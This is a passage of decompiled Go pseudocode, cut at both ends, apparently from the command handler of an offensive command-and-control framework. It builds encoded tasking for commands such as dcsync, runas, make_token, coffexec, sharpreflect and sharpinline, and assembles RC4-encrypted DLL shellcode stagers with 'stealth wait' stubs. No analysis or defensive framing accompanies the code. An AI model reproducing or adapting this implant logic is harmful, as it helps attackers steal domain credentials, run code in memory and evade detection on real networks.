      v581 = v865;
      v17 = v693;
      v29 = v692;
      v22 = v785;
      v18 = v926;
      v107 = v655;
      LODWORD(v109) = v846;
      v40 = v819;
      v25 = (const char *)v952;
    }
    if ( v581[1] != 3 || *(_WORD *)*v581 != 25966 || *(_BYTE *)(*v581 + 2LL) != 116 )
    {
LABEL_678:
      if ( v581[1] != 6 || *(_DWORD *)*v581 != 2037605220 || *(_WORD *)(*v581 + 4LL) != 25454 )
        goto LABEL_711;
      if ( v997 != 3 )
      {
        v265 = 0;
        v266 = 0;
        v267 = 0;
        goto LABEL_707;
      }
      if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
      {
        v1127 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, off_B4FBD0, qword_B4FBD8, qword_B4FBE0);
        v819 = v1127._1;
        v952 = (uint8 *)v1127._0;
        v257 = (void **)runtime.growslice(1, &RTYPE_string);
        v773 = v258;
        v257[1] = (void *)v819;
        if ( dword_B89DB0 != 0 )
        {
          v260 = runtime.gcWriteBarrier2();
          v259 = v952;
          *v260 = v952;
          v260[1] = *v257;
        }
        else
        {
          v259 = v952;
        }
        v916.cap = (signed __int64)v257;
        *v257 = v259;
        v1128 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, off_B4FBF0, qword_B4FBF8, qword_B4FC00);
        v602 = (uint8 *)v1128._0;
        v603 = v1128._1;
        v261 = v773;
        if ( v773 < 2 )
        {
          v952 = (uint8 *)v1128._0;
          v819 = v1128._1;
          v263 = runtime.growslice(1, &RTYPE_string);
          v603 = v819;
          v262 = v263;
          v602 = v952;
        }
        else
        {
          v262 = v916.cap;
        }
        *(_QWORD *)(v262 + 24) = v603;
        if ( dword_B89DB0 != 0 )
        {
          v264 = runtime.gcWriteBarrier2();
          *v264 = v602;
          v264[1] = *(void **)(v262 + 16);
        }
      }
      else
      {
        if ( *(_WORD *)v995 != 13944 )
        {
          v265 = 0;
          v266 = 0;
          v267 = 0;
          goto LABEL_707;
        }
        if ( *(_BYTE *)(v995 + 2) != 52 )
        {
          v265 = 0;
          v266 = 0;
          v267 = 0;
          goto LABEL_707;
        }
        v1129 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, off_B4FC10, qword_B4FC18, qword_B4FC20);
        v819 = v1129._1;
        v952 = (uint8 *)v1129._0;
        v268 = (void **)runtime.growslice(1, &RTYPE_string);
        v773 = v269;
        v268[1] = (void *)v819;
        if ( dword_B89DB0 != 0 )
        {
          v271 = runtime.gcWriteBarrier2();
          v270 = v952;
          *v271 = v952;
          v271[1] = *v268;
        }
        else
        {
          v270 = v952;
        }
        v916.cap = (signed __int64)v268;
        *v268 = v270;
        v1130 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, off_B4FC30, qword_B4FC38, qword_B4FC40);
        v602 = (uint8 *)v1130._0;
        v604 = v1130._1;
        v261 = v773;
        if ( v773 < 2 )
        {
          v952 = (uint8 *)v1130._0;
          v819 = v1130._1;
          v272 = runtime.growslice(1, &RTYPE_string);
          v604 = v819;
          v262 = v272;
          v602 = v952;
        }
        else
        {
          v262 = v916.cap;
        }
        *(_QWORD *)(v262 + 24) = v604;
        if ( dword_B89DB0 != 0 )
        {
          v273 = runtime.gcWriteBarrier2();
          *v273 = v602;
          v273[1] = *(void **)(v262 + 16);
        }
      }
      *(_QWORD *)(v262 + 16) = v602;
      v107 = v655;
      LODWORD(v109) = v846;
      v265 = v261;
      v266 = 2;
      v267 = v262;
LABEL_707:
      v274 = qword_B4FBB8 + v266;
      if ( v265 < v274 )
      {
        v802 = v274;
        v276 = runtime.growslice(qword_B4FBB8, &RTYPE_string);
        v275 = v802;
        v265 = v277;
        v274 = v278;
        v267 = v276;
      }
      else
      {
        v275 = v274;
      }
      v773 = v265;
      v772 = v274;
      v916.cap = v267;
      runtime.typedslicecopy(
        (unsigned int)&RTYPE_string,
        v267 + ((16 * (v275 - qword_B4FBB8)) & ((__int64)(v275 - qword_B4FBB8 - v265) >> 63)),
        v274 - (v275 - qword_B4FBB8),
        (_DWORD)off_B4FBB0,
        qword_B4FBB8,
        16 * (v275 - qword_B4FBB8),
        v107,
        (16 * (v275 - qword_B4FBB8)) & ((__int64)(v275 - qword_B4FBB8 - v265) >> 63),
        v109,
        v1006._0[0]);
      v880 = main.return_appended_args(
               (__int64)"dcsync",
               6,
               (__int64)v865 + (((1 - (__int64)v693) >> 63) & 0x10),
               v692 - 1,
               (__int64)(v693 - 1),
               v916.cap,
               v772,
               v773);
      v714 = v279;
      v1250 = strings.genSplit(v880, v279, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1250._0;
      v29 = v1250._1;
      v17 = (char *)v1250._2;
      v22 = v785;
      v18 = v926;
      v40 = v714;
      v25 = (const char *)v880;
LABEL_711:
      if ( v29 == 0 )
        runtime.panicIndex(0, 0, 0);
      v865 = v581;
      if ( v581[1] != 3 || *(_WORD *)*v581 != 25970 || *(_BYTE *)(*v581 + 2LL) != 103 )
      {
LABEL_749:
        v287 = v581[1];
        v288 = *v581;
        if ( (v287 == 2 && *(_WORD *)v288 == 25699
           || v287 == 5
           && (*(_DWORD *)v288 == 1768188781 && *(_BYTE *)(v288 + 4) == 114
            || *(_DWORD *)v288 == 1768189298 && *(_BYTE *)(v288 + 4) == 114)
           || v287 == 7 && *(_DWORD *)v288 == 1986359920 && *(_WORD *)(v288 + 4) == 25961 && *(_BYTE *)(v288 + 6) == 119
           || v287 == 8 && *(_QWORD *)v288 == 0x6F666E69656C6966LL
           || v287 == 3 && *(_WORD *)v288 == 25441 && *(_BYTE *)(v288 + 2) == 108)
          && v29 > 1 )
        {
          strings.Join(v581 + 2, v29 - 1, v17 - 1, &unk_910A68, 1);
          v1251 = runtime.stringtoslicebyte(0);
          v1298 = main.Utf8toUtf16(v1251._0, v1251._1, v1251._2);
          if ( v1298._0 == 0 )
          {
            v654 = 0;
            v953._0 = "(err - encoding path)";
            v953._1 = 21;
            runtime.deferreturn(
              (unsigned int)"(err - encoding path)",
              v1298._1,
              v1298._2,
              v1298._3,
              v1298._4,
              v1298._5,
              v1298._6,
              v1298._7,
              v1298._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v1132 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1298._0, v1298._1, v1298._2);
          v1133 = runtime.concatstring3(0, *v865, v865[1], &unk_910A68, 1, v1132._0, v1132._1);
          v879 = (const char *)v1133._0;
          v713 = v1133._1;
          v1252 = strings.genSplit(v1133._0, v1133._1, &unk_910A68, 1, 0, -1);
          v581 = (_QWORD *)v1252._0;
          v29 = v1252._1;
          v17 = (char *)v1252._2;
          v22 = v785;
          v18 = v926;
          v40 = v713;
          v25 = v879;
        }
        if ( v29 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( v581[1] == 2 && *(_WORD *)*v581 == 28018 && v29 >= 2 )
        {
          strings.Join(v581 + 2, v29 - 1, v17 - 1, &unk_910A68, 1);
          v1253 = runtime.stringtoslicebyte(0);
          v1299 = main.Utf8toUtf16(v1253._0, v1253._1, v1253._2);
          if ( v1299._0 == 0 )
          {
            v654 = 0;
            v953._0 = "(err - encoding path)";
            v953._1 = 21;
            runtime.deferreturn(
              (unsigned int)"(err - encoding path)",
              v1299._1,
              v1299._2,
              v1299._3,
              v1299._4,
              v1299._5,
              v1299._6,
              v1299._7,
              v1299._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v1134 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1299._0, v1299._1, v1299._2);
          v1135 = runtime.concatstring2(0, &unk_84C12F, 3, v1134._0, v1134._1);
          v878 = (const char *)v1135._0;
          v712 = v1135._1;
          v1254 = strings.genSplit(v1135._0, v1135._1, &unk_910A68, 1, 0, -1);
          v581 = (_QWORD *)v1254._0;
          v29 = v1254._1;
          v17 = (char *)v1254._2;
          v22 = v785;
          v18 = v926;
          v40 = v712;
          v25 = v878;
        }
        if ( v29 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( v581[1] == 2 && (*(_WORD *)*v581 == 28771 || *(_WORD *)*v581 == 30317) && v29 >= 3 )
        {
          v938 = v581;
          v1136 = strings.Join(v581 + 2, v29 - 1, v17 - 1, &unk_910A68, 1);
          v1307 = `github.com/mattn/go-shellwords.Parse`(v1136._0, v1136._1);
          v605 = v1307._1;
          v606 = v1307._2;
          v607 = v1307._3;
          v608 = v1307._4;
          v609 = v1307._5;
          v610 = v1307._6;
          v611 = v1307._7;
          v612 = v1307._8;
          if ( v1307._3 != 0 )
            goto LABEL_789;
          if ( v1307._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          v774 = v1307._1;
          v917 = v1307._0;
          v1255 = runtime.stringtoslicebyte(0);
          v1300 = main.Utf8toUtf16(v1255._0, v1255._1, v1255._2);
          if ( v1300._0 == 0 )
          {
            v654 = 0;
            v953._0 = "(err - encoding path)";
            v953._1 = 21;
            runtime.deferreturn(
              (unsigned int)"(err - encoding path)",
              v1300._1,
              v1300._2,
              v1300._3,
              v1300._4,
              v1300._5,
              v1300._6,
              v1300._7,
              v1300._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          if ( v774 <= 1 )
            runtime.panicIndex(1, v1300._1, 1);
          v687 = v1300._2;
          v686 = v1300._1;
          v860 = v1300._0;
          v1256 = runtime.stringtoslicebyte(0);
          v1301 = main.Utf8toUtf16(v1256._0, v1256._1, v1256._2);
          if ( v1301._0 == 0 )
          {
            v654 = 0;
            v953._0 = "(err - encoding path)";
            v953._1 = 21;
            runtime.deferreturn(
              (unsigned int)"(err - encoding path)",
              v1301._1,
              v1301._2,
              v1301._3,
              v1301._4,
              v1301._5,
              v1301._6,
              v1301._7,
              v1301._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v767 = v1301._2;
          v766 = v1301._1;
          v915 = v1301._0;
          v1137 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v860, v686, v687);
          v913 = v1137._0;
          v764 = v1137._1;
          v1138 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v915, v766, v767);
          v1139 = runtime.concatstring5(
                    0,
                    *v938,
                    v938[1],
                    (unsigned int)&unk_910A68,
                    1,
                    v913,
                    v764,
                    (unsigned int)&unk_910A68,
                    1,
                    v1138._0,
                    v1138._1);
          v877 = (const char *)v1139._0;
          v711 = v1139._1;
          v1257 = strings.genSplit(v1139._0, v1139._1, &unk_910A68, 1, 0, -1);
          v581 = (_QWORD *)v1257._0;
          v29 = v1257._1;
          v17 = (char *)v1257._2;
          v22 = v785;
          v18 = v926;
          v40 = v711;
          v25 = v877;
        }
        if ( v29 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( v581[1] != 8 || *(_QWORD *)*v581 != 0x64616F6C6E776F64LL || v29 <= 1 )
          goto LABEL_803;
        v1140 = strings.Join(v581 + 2, v29 - 1, v17 - 1, &unk_910A68, 1);
        v1308 = `github.com/mattn/go-shellwords.Parse`(v1140._0, v1140._1);
        v605 = v1308._1;
        v606 = v1308._2;
        v607 = v1308._3;
        v608 = v1308._4;
        v609 = v1308._5;
        v610 = v1308._6;
        v611 = v1308._7;
        v612 = v1308._8;
        if ( v1308._3 == 0 )
        {
          if ( v1308._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          v765 = v1308._1;
          v914 = v1308._0;
          v1258 = runtime.stringtoslicebyte(0);
          v1302 = main.Utf8toUtf16(v1258._0, v1258._1, v1258._2);
          if ( v1302._0 == 0 )
          {
            v654 = 0;
            v953._0 = "(err - encoding path)";
            v953._1 = 21;
            runtime.deferreturn(
              (unsigned int)"(err - encoding path)",
              v1302._1,
              v1302._2,
              v1302._3,
              v1302._4,
              v1302._5,
              v1302._6,
              v1302._7,
              v1302._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v1141 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1302._0, v1302._1, v1302._2);
          if ( v765 == 2 )
          {
            v1142 = runtime.concatstring4(
                      0,
                      "download ",
                      9,
                      v1141._0,
                      v1141._1,
                      &unk_910A68,
                      1,
                      *(_QWORD *)(v914 + 16),
                      *(_QWORD *)(v914 + 24));
            v613 = (const char *)v1142._0;
            v614 = v1142._1;
          }
          else
          {
            v1143 = runtime.concatstring2(0, "download ", 9, v1141._0, v1141._1);
            v613 = (const char *)v1143._0;
            v614 = v1143._1;
          }
          v710 = v614;
          v876 = v613;
          v1259 = strings.genSplit(v613, v614, &unk_910A68, 1, 0, -1);
          v581 = (_QWORD *)v1259._0;
          v29 = v1259._1;
          v17 = (char *)v1259._2;
          v22 = v785;
          v18 = v926;
          v40 = v710;
          v25 = v876;
LABEL_803:
          if ( v29 == 0 )
            runtime.panicIndex(0, 0, 0);
          v693 = v17;
          v692 = v29;
          v865 = v581;
          if ( v581[1] == 5 && *(_DWORD *)*v581 == 1634628978 && *(_BYTE *)(*v581 + 4LL) == 115 && v29 >= 5 )
          {
            v1260 = runtime.stringtoslicebyte(0);
            v1303 = main.Utf8toUtf16(v1260._0, v1260._1, v1260._2);
            if ( v1303._0 == 0 )
            {
              v654 = 0;
              v953._0 = "(err - encoding path)";
              v953._1 = 21;
              runtime.deferreturn(
                (unsigned int)"(err - encoding path)",
                v1303._1,
                v1303._2,
                v1303._3,
                v1303._4,
                v1303._5,
                v1303._6,
                v1303._7,
                v1303._8);
              result._0 = v654;
              result._2 = v953._1;
              result._1 = v953._0;
              return result;
            }
            v1144 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1303._0, v1303._1, v1303._2);
            v289 = v865;
            v865[5] = v1144._1;
            if ( dword_B89DB0 != 0 )
            {
              v290 = runtime.gcWriteBarrier2();
              *v290 = (void *)v1144._0;
              v290[1] = (void *)v289[4];
            }
            v289[4] = v1144._0;
            v1145 = strings.Join(v289, v692, v693, &unk_910A68, 1);
            v17 = v693;
            v22 = v785;
            v18 = v926;
            v40 = v1145._1;
            v25 = (const char *)v1145._0;
            v581 = v865;
            v29 = v692;
          }
          if ( v581[1] == 10 && *(_QWORD *)*v581 == 0x6B6F745F656B616DLL && *(_WORD *)(*v581 + 8LL) == 28261 && v29 >= 5 )
          {
            v1261 = runtime.stringtoslicebyte(0);
            v1304 = main.Utf8toUtf16(v1261._0, v1261._1, v1261._2);
            if ( v1304._0 == 0 )
            {
              v654 = 0;
              v953._0 = "(err - encoding path)";
              v953._1 = 21;
              runtime.deferreturn(
                (unsigned int)"(err - encoding path)",
                v1304._1,
                v1304._2,
                v1304._3,
                v1304._4,
                v1304._5,
                v1304._6,
                v1304._7,
                v1304._8);
              result._0 = v654;
              result._2 = v953._1;
              result._1 = v953._0;
              return result;
            }
            v1146 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1304._0, v1304._1, v1304._2);
            v291 = v865;
            v865[7] = v1146._1;
            if ( dword_B89DB0 != 0 )
            {
              v292 = runtime.gcWriteBarrier2();
              *v292 = (void *)v1146._0;
              v292[1] = (void *)v291[6];
            }
            v291[6] = v1146._0;
            v1147 = strings.Join(v291, v692, v693, &unk_910A68, 1);
            v17 = v693;
            v22 = v785;
            v18 = v926;
            v40 = v1147._1;
            v25 = (const char *)v1147._0;
            v581 = v865;
            v29 = v692;
          }
          if ( v581[1] != 2 || *(_WORD *)*v581 != 29548 || v29 <= 1 )
          {
LABEL_832:
            if ( v29 == 0 )
              runtime.panicIndex(0, 0, 0);
            if ( v581[1] == 6 && *(_DWORD *)*v581 == 1920234348 && *(_WORD *)(*v581 + 4LL) == 25957 )
            {
              if ( (unsigned __int64)v29 < 2 )
                runtime.panicSliceB(2, v29);
              v799 = v40;
              v798 = v17;
              v797 = v29;
              v937 = v581;
              v936 = v25;
              v819 = (__int64)(v17 - 2);
              v818 = v29 - 2;
              v951 = (char *)v581 + (((2 - (__int64)v17) >> 63) & 0x20);
              v1151 = strings.Join(v951, v29 - 2, v17 - 2, &unk_910A68, 1);
              v1152 = runtime.concatstring2(0, &unk_84C132, 3, v1151._0, v1151._1);
              v617 = (char *)v1152._0;
              v618 = v1152._1;
              v293 = v797;
              if ( v797 > 2 )
              {
                v796 = v1152._1;
                v935 = (char *)v1152._0;
                strings.Join(v951, v818, v819, &unk_910A68, 1);
                v1264 = runtime.stringtoslicebyte(0);
                v1306 = main.Utf8toUtf16(v1264._0, v1264._1, v1264._2);
                if ( v1306._0 == 0 )
                {
                  v654 = 0;
                  v953._0 = "(err - encoding path)";
                  v953._1 = 21;
                  runtime.deferreturn(
                    (unsigned int)"(err - encoding path)",
                    v1306._1,
                    v1306._2,
                    v1306._3,
                    v1306._4,
                    v1306._5,
                    v1306._6,
                    v1306._7,
                    v1306._8);
                  result._0 = v654;
                  result._2 = v953._1;
                  result._1 = v953._0;
                  return result;
                }
                v1153 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1306._0, v1306._1, v1306._2);
                v1154 = runtime.concatstring4(0, "lstree ", 7, v937[2], v937[3], &unk_910A68, 1, v1153._0, v1153._1);
                v874 = (const char *)v1154._0;
                v708 = v1154._1;
                v1265 = strings.genSplit(v1154._0, v1154._1, &unk_910A68, 1, 0, -1);
                v17 = (char *)v1265._2;
                v293 = v1265._1;
                v294 = (_QWORD *)v1265._0;
                v295 = v708;
                v296 = v874;
                v617 = v935;
                v618 = v796;
              }
              else
              {
                v17 = v798;
                v294 = v937;
                v295 = v799;
                v296 = v936;
              }
              v297 = v618;
              v29 = v293;
              v40 = v295;
              v22 = v297;
              v298 = v296;
              v18 = v617;
              v581 = v294;
              v25 = v298;
            }
            if ( v29 == 0 )
              runtime.panicIndex(0, 0, 0);
            v819 = v40;
            v952 = (uint8 *)v25;
            v693 = v17;
            v692 = v29;
            v865 = v581;
            v299 = v581[1];
            v300 = *v581;
            if ( v299 == 6 && *(_DWORD *)v300 == 1920234352 && *(_WORD *)(v300 + 4) == 25957 )
            {
              v18 = (char *)&unk_84C001;
              v22 = 2;
            }
            v785 = v22;
            v926 = v18;
            LOBYTE(tab) = runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59178, v300, v299)._1;
            if ( (_BYTE)tab == 0 )
            {
              v622 = v692;
              v621 = v865;
              v623 = v693;
              v315 = v819;
              v316 = v952;
              goto LABEL_874;
            }
            if ( v997 == 3 )
            {
              if ( (v151 = v995, *(_WORD *)v995 == 14456) && *(_BYTE *)(v995 + 2) == 54
                || *(_WORD *)v995 == 13944 && *(_BYTE *)(v995 + 2) == 52 )
              {
                v301 = (_QWORD *)runtime.mapaccess1_faststr(
                                   &`RTYPE_map[string]map[string][]uint8`,
                                   qword_B59178,
                                   *v865,
                                   v865[1]);
                v302 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v301, v995, 3);
                v1155 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, *v302, v302[1], v302[2]);
                v912 = v1155._0;
                v763 = v1155._1;
                if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                {
                  v303 = runtime.growslice(1, &RTYPE_string);
                  *(_QWORD *)(v303 + 8) = 7;
                  if ( dword_B89DB0 != 0 )
                  {
                    v305 = *(void **)v303;
                    *runtime.gcWriteBarrier1() = v305;
                  }
                  *(_QWORD *)v303 = "_coffee";
                  v306 = 1;
                  v307 = v303;
                }
                else if ( *(_WORD *)v995 == 13944 )
                {
                  if ( *(_BYTE *)(v995 + 2) == 52 )
                  {
                    v308 = runtime.growslice(1, &RTYPE_string);
                    *(_QWORD *)(v308 + 8) = 6;
                    if ( dword_B89DB0 != 0 )
                    {
                      v309 = *(void **)v308;
                      *runtime.gcWriteBarrier1() = v309;
                    }
                    *(_QWORD *)v308 = "coffee";
                    v306 = 1;
                    v307 = v308;
                  }
                  else
                  {
                    v304 = 0;
                    v306 = 0;
                    v307 = 0;
                  }
                }
                else
                {
                  v304 = 0;
                  v306 = 0;
                  v307 = 0;
                }
                v310 = qword_B4FB98;
                v311 = qword_B4FB98 + v306;
                if ( v304 < qword_B4FB98 + v306 )
                {
                  v795 = qword_B4FB98 + v306;
                  v313 = runtime.growslice(qword_B4FB98, &RTYPE_string);
                  v312 = v795;
                  v311 = v314;
                  v307 = v313;
                }
                else
                {
                  v312 = qword_B4FB98 + v306;
                }
                v783 = v304;
                v781 = v311;
                v924 = v307;
                runtime.typedslicecopy(
                  (unsigned int)&RTYPE_string,
                  v307 + ((16 * (v312 - qword_B4FB98)) & ((__int64)(v312 - qword_B4FB98 - v304) >> 63)),
                  v311 - (v312 - qword_B4FB98),
                  (_DWORD)off_B4FB90,
                  qword_B4FB98,
                  16 * (v312 - qword_B4FB98),
                  v310,
                  v311 - (v312 - qword_B4FB98),
                  (_DWORD)off_B4FB90,
                  v1006._0[0]);
                v1156 = strings.Join(v924, v781, v783, &unk_910A68, 1);
                v1157 = runtime.concatstring4(0, "coffexec ", 9, v1156._0, v1156._1, &unk_910A68, 1, v912, v763);
                v619 = (uint8 *)v1157._0;
                v620 = v1157._1;
                if ( v692 > 1 )
                {
                  v934 = v1157._0;
                  v794 = v1157._1;
                  v1158 = strings.Join(v865 + 2, v692 - 1, v693 - 1, &unk_910A68, 1);
                  v1159 = runtime.concatstring3(0, v934, v794, &unk_910A68, 1, v1158._0, v1158._1);
                  v619 = (uint8 *)v1159._0;
                  v620 = v1159._1;
                }
                v707 = v620;
                v873 = v619;
                v1266 = strings.genSplit(v619, v620, &unk_910A68, 1, 0, -1);
                v621 = (_QWORD *)v1266._0;
                v622 = v1266._1;
                v623 = (char *)v1266._2;
                v315 = v707;
                v316 = v873;
LABEL_874:
                if ( v622 == 0 )
                  runtime.panicIndex(0, 0, 0);
                v819 = v315;
                v693 = v623;
                v692 = v622;
                v865 = v621;
                v952 = v316;
                if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59168, *v621, v621[1])._1 != 0 )
                {
                  v322 = (_QWORD *)runtime.mapaccess1_faststr(
                                     &`RTYPE_map[string]map[string][]uint8`,
                                     qword_B59168,
                                     *v865,
                                     v865[1]);
                  v323 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v322, "x86x64", 6);
                  v1160 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, *v323, v323[1], v323[2]);
                  v1161 = runtime.concatstring2(0, "sharpreflect ", 13, v1160._0, v1160._1);
                  v624 = (uint8 *)v1161._0;
                  v625 = v1161._1;
                  if ( v692 > 1 )
                  {
                    v793 = v1161._1;
                    v933 = v1161._0;
                    v1162 = strings.Join(v865 + 2, v692 - 1, v693 - 1, &unk_910A68, 1);
                    v1163 = runtime.concatstring3(0, v933, v793, &unk_910A68, 1, v1162._0, v1162._1);
                    v624 = (uint8 *)v1163._0;
                    v625 = v1163._1;
                  }
                  v706 = v625;
                  v872 = v624;
                  v1267 = strings.genSplit(v624, v625, &unk_910A68, 1, 0, -1);
                  v318 = (_QWORD *)v1267._0;
                  v317 = v1267._1;
                  v319 = (char *)v1267._2;
                  v320 = v706;
                  v321 = v872;
                }
                else
                {
                  v317 = v692;
                  v318 = v865;
                  v319 = v693;
                  v320 = v819;
                  v321 = v952;
                }
                if ( v317 == 0 )
                  runtime.panicIndex(0, 0, 0);
                v819 = v320;
                v952 = v321;
                v693 = v319;
                v692 = v317;
                v865 = v318;
                if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59170, *v318, v318[1])._1 != 0 )
                {
                  v329 = (_QWORD *)runtime.mapaccess1_faststr(
                                     &`RTYPE_map[string]map[string][]uint8`,
                                     qword_B59170,
                                     *v865,
                                     v865[1]);
                  v330 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v329, "x86x64", 6);
                  v1164 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, *v330, v330[1], v330[2]);
                  v1165 = runtime.concatstring2(0, "sharpinline ", 12, v1164._0, v1164._1);
                  v626 = (uint8 *)v1165._0;
                  v627 = v1165._1;
                  if ( v692 > 1 )
                  {
                    v792 = v1165._1;
                    v932 = v1165._0;
                    v1166 = strings.Join(v865 + 2, v692 - 1, v693 - 1, &unk_910A68, 1);
                    v1167 = runtime.concatstring3(0, v932, v792, &unk_910A68, 1, v1166._0, v1166._1);
                    v626 = (uint8 *)v1167._0;
                    v627 = v1167._1;
                  }
                  v705 = v627;
                  v871 = v626;
                  v1268 = strings.genSplit(v626, v627, &unk_910A68, 1, 0, -1);
                  v325 = (_QWORD *)v1268._0;
                  v324 = v1268._1;
                  v326 = (char *)v1268._2;
                  v327 = v705;
                  v328 = v871;
                }
                else
                {
                  v324 = v692;
                  v325 = v865;
                  v326 = v693;
                  v327 = v819;
                  v328 = v952;
                }
                if ( v324 == 0 )
                  runtime.panicIndex(0, 0, 0);
                v819 = v327;
                v952 = v328;
                v693 = v326;
                v692 = v324;
                v865 = v325;
                if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59140, *v325, v325[1])._1 != 0 )
                {
                  main.GenRandomBytes(8);
                  v1269 = runtime.stringtoslicebyte(v826);
                  v734 = v1269._1;
                  v897 = v1269._0;
                  main.GenRandomBytes(8);
                  v1270 = runtime.stringtoslicebyte(v825);
                  v898 = v1270._0;
                  v736 = v1270._2;
                  v735 = v1270._1;
                  strings.Join((char *)v865 + (((1 - (__int64)v693) >> 63) & 0x10), v692 - 1, v693 - 1, &unk_910A68, 1);
                  if ( v997 == 3 && *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                  {
                    v1271 = runtime.stringtoslicebyte(v824);
                    v1168 = main.bytes_to_opcode86(v1271._0, v1271._1, v1271._2, 1);
                    v628 = v1168._0;
                    v629 = v1168._1;
                  }
                  else
                  {
                    v1272 = runtime.stringtoslicebyte(v823);
                    v1311 = main.bytes_to_opcode64(v1272._0, v1272._1, v1272._2, 1);
                    v628 = v1311._0;
                    v629 = v1311._1;
                    v333 = v1311._8;
                  }
                  v755 = v629;
                  v906 = v628;
                  v1273 = main.pack_staging_args(0, 0, 0, 0, 0, 0, 0, 0, v333, 0, 0, 0, 0);
                  v630 = v1273._0;
                  v631 = v1273._2;
                  v334 = v1273._1 + 1LL;
                  if ( v1273._2 < (unsigned __int64)(v1273._1 + 1LL) )
                    v630 = runtime.growslice(1, &RTYPE_uint8);
                  *(_BYTE *)(v334 + v630 - 1) = 0;
                  if ( v997 == 3 && *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                  {
                    jmp_opcode = main.get_jmp_opcode(v630, v334, v631, 1);
                    v632 = jmp_opcode._0;
                    v633 = jmp_opcode._1;
                  }
                  else
                  {
                    v1170 = main.get_jmp_opcode(v630, v334, v631, 0);
                    v632 = v1170._0;
                    v633 = v1170._1;
                  }
                  v684 = v633;
                  v858 = v632;
                  v335 = (_QWORD *)runtime.mapaccess1_faststr(
                                     &`RTYPE_map[string]map[string][]uint8`,
                                     qword_B59140,
                                     *v865,
                                     v865[1]);
                  v336 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v335, v995, v997);
                  v337 = *(_QWORD *)(v336 + 16);
                  v338 = *(_QWORD *)(v336 + 8);
                  v339 = v734;
                  v340 = v338 + v734;
                  v341 = *(uint8 **)v336;
                  if ( v337 < v338 + v734 )
                  {
                    v732 = v338;
                    v341 = (uint8 *)runtime.growslice(v734, &RTYPE_uint8);
                    v338 = v732;
                    v339 = v734;
                  }
                  v733 = v337;
                  v732 = v340;
                  v896 = v341;
                  runtime.memmove(&v341[v338], v897, v339);
                  v1274 = main.rc4EncryptDllToBytes(v896, v732, v733, v898, v735, v736);
                  v634 = v1274._0;
                  v635 = v1274._1;
                  v636 = v1274._2;
                  v342 = v735;
                  v343 = v1274._1 + v735;
                  if ( v1274._2 < (unsigned __int64)(v1274._1 + v735) )
                  {
                    v761 = v1274._1;
                    v634 = runtime.growslice(v735, &RTYPE_uint8);
                    v342 = v735;
                    v343 = v344;
                    v635 = v761;
                  }
                  v762 = v636;
                  v761 = v343;
                  v911 = v634;
                  runtime.memmove(v634 + v635, v898, v342);
                  if ( v997 != 3 )
                    goto LABEL_1022;
                  v348 = v995;
                  if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                  {
                    v1171 = main.bytes_to_opcode86(v911, v761, v762, 0);
                    v1172 = runtime.concatstring2(0, v906, v755, v1171._0, v1171._1);
                    v906 = v1172._0;
                    v755 = v1172._1;
                    v353 = (_QWORD *)runtime.mapaccess1_faststr(
                                       &`RTYPE_map[string]map[string][]uint8`,
                                       qword_B59158,
                                       "stage_core_wait",
                                       15);
                    v354 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v353, v995, 3);
                    v1173 = main.convert_shellcode(*v354, v354[1], v354[2], 0);
                    runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v858, v684, v906, v755, v1173._0, v1173._1);
                  }
                  else
                  {
                    if ( *(_WORD *)v995 != 13944 || *(_BYTE *)(v995 + 2) != 52 )
                      goto LABEL_1022;
                    v1312 = main.bytes_to_opcode64(v911, v761, v762, 0);
                    v1174 = runtime.concatstring2(0, v906, v755, v1312._0, v1312._1);
                    v906 = v1174._0;
                    v755 = v1174._1;
                    if ( qword_B89910 != 0 )
                    {
                      v358 = (_QWORD *)runtime.mapaccess1_faststr(
                                         &`RTYPE_map[string]map[string][]uint8`,
                                         qword_B59158,
                                         "stage_core_stealth_wait",
                                         23);
